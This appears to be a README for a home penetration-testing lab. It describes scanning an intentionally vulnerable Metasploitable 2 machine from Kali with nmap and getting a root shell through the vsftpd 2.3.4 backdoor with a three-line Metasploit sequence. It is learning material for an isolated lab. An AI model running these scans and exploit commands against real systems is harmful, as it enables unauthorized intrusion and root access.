# Home Cybersecurity Lab — Metasploitable 2

A personal lab for practicing offensive security fundamentals in an isolated
environment, built with VirtualBox, Kali Linux, and Metasploitable 2.

## Setup
- **Hypervisor:** VirtualBox
- **Attacker machine:** Kali Linux
- **Target machine:** Metasploitable 2
- **Network:** VirtualBox NAT Network (isolated from host LAN)

## Network
- Kali: 10.0.2.4
- Metasploitable 2: 10.0.2.5
- Gateway: 10.0.2.1

## Reconnaissance
Ran a full port scan with service detection:

\`\`\`
nmap -sV 10.0.2.5
\`\`\`

Key findings:
- Port 21: vsftpd 2.3.4 (known backdoor)
- Port 23: telnet (unencrypted, weak default creds)
- Port 139/445: Samba 3.X (older, vulnerable versions)
- Port 1524: bindshell (unauthenticated root shell)
- Port 6667: UnrealIRCd (known backdoor)

Full scan output: [02-recon/nmap-scan.txt](02-recon/nmap-scan.txt)

## Exploitation: vsftpd 2.3.4 Backdoor
Used Metasploit to exploit the known backdoor in vsftpd 2.3.4.

\`\`\`
msf6 > use exploit/unix/ftp/vsftpd_234_backdoor
msf6 > set RHOSTS 10.0.2.5
msf6 > run
\`\`\`

Result: obtained a root shell, confirmed with \`whoami\` and \`id\`.

Full write-up: [03-exploits/vsftpd-backdoor.md](03-exploits/vsftpd-backdoor.md)

## What I learned
- How to isolate a virtual lab network so testing stays contained
- How to read and interpret an nmap service scan
- How outdated software versions map to known CVEs / backdoors
- How to use Metasploit to exploit a known vulnerability end-to-end

## Disclaimer
All testing performed against machines I own, in an isolated network with
no internet-facing exposure. Never test systems without explicit authorization.